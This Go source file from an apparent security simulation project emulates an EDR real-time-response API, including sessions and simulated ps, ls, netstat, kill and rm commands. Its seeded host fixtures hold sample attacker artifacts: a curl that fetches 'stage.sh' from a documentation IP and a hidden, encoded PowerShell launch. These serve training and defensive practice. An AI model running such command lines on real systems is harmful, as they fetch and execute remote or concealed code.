package edr

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"sort"
	"strconv"
	"strings"
	"time"

	"github.com/dustinnoe/simverse/internal/store"
	"github.com/dustinnoe/simverse/internal/twins/saas/saasutil"
)

func defaultRuntimeForDevice(d Device, now string) hostRuntime {
	switch strings.ToLower(d.PlatformName) {
	case "linux":
		return hostRuntime{
			DeviceID: d.DeviceID,
			Processes: []HostProcess{
				{PID: 1, PPID: 0, Name: "systemd", User: "root", Cmdline: "/sbin/init"},
				{PID: 742, PPID: 1, Name: "sshd", User: "root", Cmdline: "sshd: /usr/sbin/sshd -D"},
				{PID: 1180, PPID: 1, Name: "falcon-sensor", User: "root", Cmdline: "/opt/CrowdStrike/falcon-sensor"},
				{PID: 1420, PPID: 1, Name: "nginx", User: "www-data", Cmdline: "nginx: worker process"},
				{PID: 4912, PPID: 1420, Name: "curl", User: "www-data", Cmdline: "curl -s http://198.51.100.99/stage.sh"},
			},
			Files: []HostFile{
				{Path: "/tmp/stage.sh", Size: 2048, Modified: now},
				{Path: "/etc/nginx/nginx.conf", Size: 1542, Modified: now},
				{Path: "/var/log/syslog", Size: 84210, Modified: now},
			},
		}
	case "mac", "macos":
		return hostRuntime{
			DeviceID: d.DeviceID,
			Processes: []HostProcess{
				{PID: 1, PPID: 0, Name: "launchd", User: "root", Cmdline: "/sbin/launchd"},
				{PID: 318, PPID: 1, Name: "WindowServer", User: "_windowserver", Cmdline: "/System/Library/PrivateFrameworks/SkyLight.framework/Resources/WindowServer"},
				{PID: 912, PPID: 1, Name: "com.crowdstrike.falcon.Agent", User: "root", Cmdline: "/Applications/Falcon.app/Contents/Resources/falconctl"},
				{PID: 2204, PPID: 318, Name: "zsh", User: "developer", Cmdline: "-zsh"},
			},
			Files: []HostFile{
				{Path: "/Users/developer/Downloads/update.pkg", Size: 40960, Modified: now},
				{Path: "/Users/developer/.zshrc", Size: 512, Modified: now},
			},
		}
	default:
		return hostRuntime{
			DeviceID: d.DeviceID,
			Processes: []HostProcess{
				{PID: 4, PPID: 0, Name: "System", User: "NT AUTHORITY\\SYSTEM", Cmdline: "System"},
				{PID: 612, PPID: 488, Name: "lsass.exe", User: "NT AUTHORITY\\SYSTEM", Cmdline: `C:\Windows\System32\lsass.exe`},
				{PID: 1024, PPID: 612, Name: "svchost.exe", User: "NT AUTHORITY\\NETWORK SERVICE", Cmdline: `C:\Windows\System32\svchost.exe -k NetworkService`},
				{PID: 2480, PPID: 1920, Name: "explorer.exe", User: "CORP\\jdoe", Cmdline: `C:\Windows\explorer.exe`},
				{PID: 3104, PPID: 612, Name: "CSFalconService.exe", User: "NT AUTHORITY\\SYSTEM", Cmdline: `C:\Program Files\CrowdStrike\CSFalconService.exe`},
				{PID: 4820, PPID: 2480, Name: "powershell.exe", User: "CORP\\jdoe", Cmdline: "powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAA9AE4AZQB3AC0ATwBiAGoAZQBjAHQA"},
			},
			Files: []HostFile{
				{Path: `C:\Users\Public\payload.exe`, Size: 184320, Modified: now},
				{Path: `C:\Users\Public\notes.txt`, Size: 412, Modified: now},
				{Path: `C:\Windows\System32\cmd.exe`, Size: 289792, Modified: now},
			},
		}
	}
}

func (t *Twin) loadHostRuntimeLocked(ctx context.Context, d Device) (hostRuntime, error) {
	var rt hostRuntime
	err := t.repo.Get(ctx, kindHostRuntime, d.DeviceID, &rt)
	if err == nil {
		return rt, nil
	}
	if !errors.Is(err, store.ErrNotFound) {
		return rt, err
	}
	rt = defaultRuntimeForDevice(d, store.NowUTC())
	if err := t.repo.Put(ctx, kindHostRuntime, d.DeviceID, rt); err != nil {
		return rt, err
	}
	return rt, nil
}

func defaultPWDForPlatform(platform string) string {
	switch strings.ToLower(platform) {
	case "linux", "mac", "macos":
		return "/tmp"
	default:
		return `C:\Users\Public`
	}
}

func (t *Twin) handleRTRSessions(w http.ResponseWriter, r *http.Request, start time.Time, cred saasutil.Credential) {
	switch r.Method {
	case http.MethodPost:
		t.handleCreateRTRSession(w, r, start, cred)
	case http.MethodGet:
		t.handleGetRTRSessions(w, r, start)
	case http.MethodDelete:
		t.handleDeleteRTRSession(w, r, start)
	default:
		writeFalconError(w, start, http.StatusMethodNotAllowed, http.StatusMethodNotAllowed, "method not allowed")
	}
}

func (t *Twin) handleCreateRTRSession(w http.ResponseWriter, r *http.Request, start time.Time, cred saasutil.Credential) {
	var req struct {
		DeviceID     string `json:"device_id"`
		QueueOffline bool   `json:"queue_offline"`
	}
	if err := saasutil.DecodeJSON(r, &req); err != nil {
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, "invalid JSON request body")
		return
	}
	deviceID := strings.TrimSpace(req.DeviceID)
	if deviceID == "" {
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, "device_id is required")
		return
	}

	now := store.NowUTC()
	t.mu.Lock()
	if err := t.ensureBootstrappedLocked(r.Context()); err != nil {
		t.mu.Unlock()
		writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to bootstrap devices")
		return
	}
	var dev Device
	err := t.repo.Get(r.Context(), kindDevice, deviceID, &dev)
	if errors.Is(err, store.ErrNotFound) {
		t.mu.Unlock()
		writeFalconError(w, start, http.StatusNotFound, http.StatusNotFound, fmt.Sprintf("device not found: %s", deviceID))
		return
	}
	if err != nil {
		t.mu.Unlock()
		writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to load device")
		return
	}

	sess := RTRSession{
		SessionID:     store.NewUUIDv7(),
		DeviceID:      dev.DeviceID,
		Hostname:      dev.Hostname,
		PlatformName:  dev.PlatformName,
		PWD:           defaultPWDForPlatform(dev.PlatformName),
		OfflineQueued: req.QueueOffline,
		Complete:      true,
		Scripts:       []string{},
		Commands:      []RTRCommandRecord{},
		CreatedAt:     now,
		UpdatedAt:     now,
	}
	if err := t.repo.Put(r.Context(), kindRTRSession, sess.SessionID, sess); err != nil {
		t.mu.Unlock()
		writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to create RTR session")
		return
	}
	t.mu.Unlock()

	t.emitTelemetry("security", "info", fmt.Sprintf("EDR RTR session %s started on %s (%s)", sess.SessionID, dev.Hostname, dev.DeviceID), map[string]any{
		"session_id":    sess.SessionID,
		"device_id":     dev.DeviceID,
		"hostname":      dev.Hostname,
		"platform_name": dev.PlatformName,
		"actor":         firstNonEmpty(cred.Owner, cred.ClientID, "simverse-edr"),
	})

	writeFalconOK(w, start, http.StatusCreated, []RTRSession{sess}, nil)
}

func (t *Twin) handleGetRTRSessions(w http.ResponseWriter, r *http.Request, start time.Time) {
	ids := parseIDsQuery(r)
	if sid := strings.TrimSpace(r.URL.Query().Get("session_id")); sid != "" {
		ids = append(ids, sid)
	}

	t.mu.Lock()
	if len(ids) == 0 {
		recs, err := t.repo.List(r.Context(), kindRTRSession)
		t.mu.Unlock()
		if err != nil {
			writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to list RTR sessions")
			return
		}
		out := make([]RTRSession, 0, len(recs))
		for _, rec := range recs {
			var s RTRSession
			if err := json.Unmarshal(rec.Payload, &s); err == nil {
				out = append(out, s)
			}
		}
		writeFalconOK(w, start, http.StatusOK, out, nil)
		return
	}

	found := make([]RTRSession, 0, len(ids))
	var errs []FalconError
	for _, id := range ids {
		var s RTRSession
		err := t.repo.Get(r.Context(), kindRTRSession, id, &s)
		if errors.Is(err, store.ErrNotFound) {
			errs = append(errs, FalconError{Code: http.StatusNotFound, Message: "session not found: " + id, ID: id})
			continue
		}
		if err != nil {
			t.mu.Unlock()
			writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to read RTR session")
			return
		}
		found = append(found, s)
	}
	t.mu.Unlock()

	if len(found) == 0 && len(errs) > 0 {
		writeFalconOK(w, start, http.StatusNotFound, []RTRSession{}, nil, errs...)
		return
	}
	writeFalconOK(w, start, http.StatusOK, found, nil, errs...)
}

func (t *Twin) handleDeleteRTRSession(w http.ResponseWriter, r *http.Request, start time.Time) {
	sid := strings.TrimSpace(r.URL.Query().Get("session_id"))
	if sid == "" {
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, "session_id query parameter is required")
		return
	}
	t.mu.Lock()
	deleted, err := t.repo.Delete(r.Context(), kindRTRSession, sid)
	t.mu.Unlock()
	if err != nil {
		writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to delete RTR session")
		return
	}
	if !deleted {
		writeFalconError(w, start, http.StatusNotFound, http.StatusNotFound, "session not found: "+sid)
		return
	}
	w.WriteHeader(http.StatusNoContent)
}

func (t *Twin) handleRTRActiveResponderCommand(w http.ResponseWriter, r *http.Request, start time.Time, cred saasutil.Credential) {
	switch r.Method {
	case http.MethodPost:
		t.handleExecuteRTRCommand(w, r, start, cred)
	case http.MethodGet:
		t.handleGetRTRCommand(w, r, start)
	default:
		writeFalconError(w, start, http.StatusMethodNotAllowed, http.StatusMethodNotAllowed, "method not allowed")
	}
}

func (t *Twin) handleGetRTRCommand(w http.ResponseWriter, r *http.Request, start time.Time) {
	cloudReqID := strings.TrimSpace(r.URL.Query().Get("cloud_request_id"))
	if cloudReqID == "" {
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, "cloud_request_id query parameter is required")
		return
	}
	t.mu.Lock()
	var cmd RTRCommandRecord
	err := t.repo.Get(r.Context(), kindRTRCommand, cloudReqID, &cmd)
	t.mu.Unlock()
	if errors.Is(err, store.ErrNotFound) {
		writeFalconError(w, start, http.StatusNotFound, http.StatusNotFound, "command not found: "+cloudReqID)
		return
	}
	if err != nil {
		writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to read command")
		return
	}
	writeFalconOK(w, start, http.StatusOK, []RTRCommandRecord{cmd}, nil)
}

func (t *Twin) handleExecuteRTRCommand(w http.ResponseWriter, r *http.Request, start time.Time, cred saasutil.Credential) {
	var req struct {
		BaseCommand   string `json:"base_command"`
		CommandString string `json:"command_string"`
		DeviceID      string `json:"device_id"`
		SessionID     string `json:"session_id"`
		Persist       bool   `json:"persist"`
	}
	if err := saasutil.DecodeJSON(r, &req); err != nil {
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, "invalid JSON request body")
		return
	}

	sessionID := strings.TrimSpace(req.SessionID)
	if sessionID == "" {
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, "session_id is required")
		return
	}

	cmdStr := strings.TrimSpace(req.CommandString)
	baseCmd := strings.ToLower(strings.TrimSpace(req.BaseCommand))
	if baseCmd == "" && cmdStr != "" {
		fields := strings.Fields(cmdStr)
		if len(fields) > 0 {
			baseCmd = strings.ToLower(fields[0])
		}
	}
	if cmdStr == "" && baseCmd != "" {
		cmdStr = baseCmd
	}
	if baseCmd == "" {
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, "base_command or command_string is required")
		return
	}

	switch baseCmd {
	case "ps", "ls", "netstat", "kill", "rm", "pwd", "whoami":
	default:
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, fmt.Sprintf("unsupported RTR command %q (supported: ps, ls, netstat, kill, rm, pwd, whoami)", baseCmd))
		return
	}

	now := store.NowUTC()
	t.mu.Lock()
	var sess RTRSession
	err := t.repo.Get(r.Context(), kindRTRSession, sessionID, &sess)
	if errors.Is(err, store.ErrNotFound) {
		t.mu.Unlock()
		writeFalconError(w, start, http.StatusNotFound, http.StatusNotFound, "session not found: "+sessionID)
		return
	}
	if err != nil {
		t.mu.Unlock()
		writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to load session")
		return
	}

	if req.DeviceID != "" && strings.TrimSpace(req.DeviceID) != sess.DeviceID {
		t.mu.Unlock()
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, fmt.Sprintf("device_id %q does not match session device %q", req.DeviceID, sess.DeviceID))
		return
	}

	var dev Device
	if err := t.repo.Get(r.Context(), kindDevice, sess.DeviceID, &dev); err != nil {
		t.mu.Unlock()
		writeFalconError(w, start, http.StatusNotFound, http.StatusNotFound, "session device not found: "+sess.DeviceID)
		return
	}

	rt, err := t.loadHostRuntimeLocked(r.Context(), dev)
	if err != nil {
		t.mu.Unlock()
		writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to load host runtime")
		return
	}

	stdout, stderr, mutated := executeSimulatedRTR(dev, &rt, sess.PWD, baseCmd, cmdStr)
	if mutated {
		if err := t.repo.Put(r.Context(), kindHostRuntime, dev.DeviceID, rt); err != nil {
			t.mu.Unlock()
			writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to persist host runtime")
			return
		}
	}

	cmdRec := RTRCommandRecord{
		CloudRequestID: store.NewUUIDv7(),
		SessionID:      sess.SessionID,
		DeviceID:       dev.DeviceID,
		BaseCommand:    baseCmd,
		CommandString:  cmdStr,
		Complete:       true,
		Stdout:         stdout,
		Stderr:         stderr,
		SequenceID:     len(sess.Commands) + 1,
		CreatedAt:      now,
	}

	sess.Commands = append(sess.Commands, cmdRec)
	sess.UpdatedAt = now

	if err := t.repo.Put(r.Context(), kindRTRCommand, cmdRec.CloudRequestID, cmdRec); err != nil {
		t.mu.Unlock()
		writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to persist RTR command")
		return
	}
	if err := t.repo.Put(r.Context(), kindRTRSession, sess.SessionID, sess); err != nil {
		t.mu.Unlock()
		writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to persist RTR session log")
		return
	}
	t.mu.Unlock()

	sev := "info"
	if baseCmd == "kill" || baseCmd == "rm" {
		sev = "warn"
	}
	t.emitTelemetry("security", sev, fmt.Sprintf("EDR RTR command %q executed on %s (%s)", cmdStr, dev.Hostname, dev.DeviceID), map[string]any{
		"session_id":       sess.SessionID,
		"cloud_request_id": cmdRec.CloudRequestID,
		"device_id":        dev.DeviceID,
		"hostname":         dev.Hostname,
		"base_command":     baseCmd,
		"command_string":   cmdStr,
		"actor":            firstNonEmpty(cred.Owner, cred.ClientID, "simverse-edr"),
	})

	writeFalconOK(w, start, http.StatusCreated, []RTRCommandRecord{cmdRec}, nil)
}

func executeSimulatedRTR(dev Device, rt *hostRuntime, pwd, baseCmd, cmdStr string) (stdout, stderr string, mutated bool) {
	args := strings.Fields(cmdStr)
	if len(args) > 0 && strings.EqualFold(args[0], baseCmd) {
		args = args[1:]
	}

	switch baseCmd {
	case "ps":
		procs := append([]HostProcess(nil), rt.Processes...)
		sort.Slice(procs, func(i, j int) bool { return procs[i].PID < procs[j].PID })
		var sb strings.Builder
		sb.WriteString(fmt.Sprintf("%-8s %-8s %-28s %-28s %s\n", "PID", "PPID", "NAME", "USER", "CMDLINE"))
		for _, p := range procs {
			sb.WriteString(fmt.Sprintf("%-8d %-8d %-28s %-28s %s\n", p.PID, p.PPID, p.Name, p.User, p.Cmdline))
		}
		return strings.TrimRight(sb.String(), "\n"), "", false

	case "ls":
		target := ""
		if len(args) > 0 {
			target = strings.Trim(args[0], `"'`)
		}
		var sb strings.Builder
		sb.WriteString(fmt.Sprintf("Directory: %s\n", firstNonEmpty(target, pwd)))
		matched := 0
		for _, f := range rt.Files {
			if target != "" && !strings.Contains(strings.ToLower(f.Path), strings.ToLower(target)) {
				continue
			}
			kind := "FILE"
			if f.IsDir {
				kind = "DIR"
			}
			sb.WriteString(fmt.Sprintf("%-5s %10d  %s  %s\n", kind, f.Size, f.Modified, f.Path))
			matched++
		}
		if matched == 0 {
			sb.WriteString("(empty)\n")
		}
		return strings.TrimRight(sb.String(), "\n"), "", false

	case "netstat":
		localIP := firstNonEmpty(dev.LocalIP, "10.42.10.10")
		var sb strings.Builder
		sb.WriteString(fmt.Sprintf("%-6s %-22s %-22s %-14s %s\n", "PROTO", "LOCAL ADDRESS", "FOREIGN ADDRESS", "STATE", "PID"))
		sb.WriteString(fmt.Sprintf("%-6s %-22s %-22s %-14s %s\n", "TCP", localIP+":51204", "198.51.100.1:443", "ESTABLISHED", "3104"))
		if strings.EqualFold(dev.Status, "contained") {
			sb.WriteString("# Host network contained: all non-Falcon connections blocked by sensor firewall")
		} else {
			if strings.EqualFold(dev.PlatformName, "linux") {
				sb.WriteString(fmt.Sprintf("%-6s %-22s %-22s %-14s %s\n", "TCP", "0.0.0.0:22", "0.0.0.0:0", "LISTENING", "742"))
				sb.WriteString(fmt.Sprintf("%-6s %-22s %-22s %-14s %s\n", "TCP", "0.0.0.0:443", "0.0.0.0:0", "LISTENING", "1420"))
				sb.WriteString(fmt.Sprintf("%-6s %-22s %-22s %-14s %s\n", "TCP", localIP+":49812", "198.51.100.99:80", "ESTABLISHED", "4912"))
			} else {
				sb.WriteString(fmt.Sprintf("%-6s %-22s %-22s %-14s %s\n", "TCP", "0.0.0.0:445", "0.0.0.0:0", "LISTENING", "4"))
				sb.WriteString(fmt.Sprintf("%-6s %-22s %-22s %-14s %s\n", "TCP", localIP+":52310", "198.51.100.99:443", "ESTABLISHED", "4820"))
			}
		}
		return strings.TrimRight(sb.String(), "\n"), "", false

	case "kill":
		if len(args) == 0 {
			return "", "usage: kill <pid>", false
		}
		pid, err := strconv.Atoi(strings.TrimSpace(args[0]))
		if err != nil || pid <= 0 {
			return "", fmt.Sprintf("invalid pid: %s", args[0]), false
		}
		for i, p := range rt.Processes {
			if p.PID == pid {
				rt.Processes = append(rt.Processes[:i], rt.Processes[i+1:]...)
				return fmt.Sprintf("Successfully terminated process %d (%s)", p.PID, p.Name), "", true
			}
		}
		return "", fmt.Sprintf("process %d not found", pid), false

	case "rm":
		if len(args) == 0 {
			return "", "usage: rm <path>", false
		}
		target := strings.Trim(args[len(args)-1], `"'`)
		for i, f := range rt.Files {
			if strings.EqualFold(f.Path, target) || strings.HasSuffix(strings.ToLower(f.Path), `\`+strings.ToLower(target)) || strings.HasSuffix(strings.ToLower(f.Path), "/"+strings.ToLower(target)) {
				removedPath := f.Path
				rt.Files = append(rt.Files[:i], rt.Files[i+1:]...)
				return fmt.Sprintf("Successfully removed %s", removedPath), "", true
			}
		}
		return "", fmt.Sprintf("file not found: %s", target), false

	case "pwd":
		return pwd, "", false

	case "whoami":
		if strings.EqualFold(dev.PlatformName, "windows") {
			return `NT AUTHORITY\SYSTEM`, "", false
		}
		return "root", "", false

	default:
		return "", "unsupported command: " + baseCmd, false
	}
}
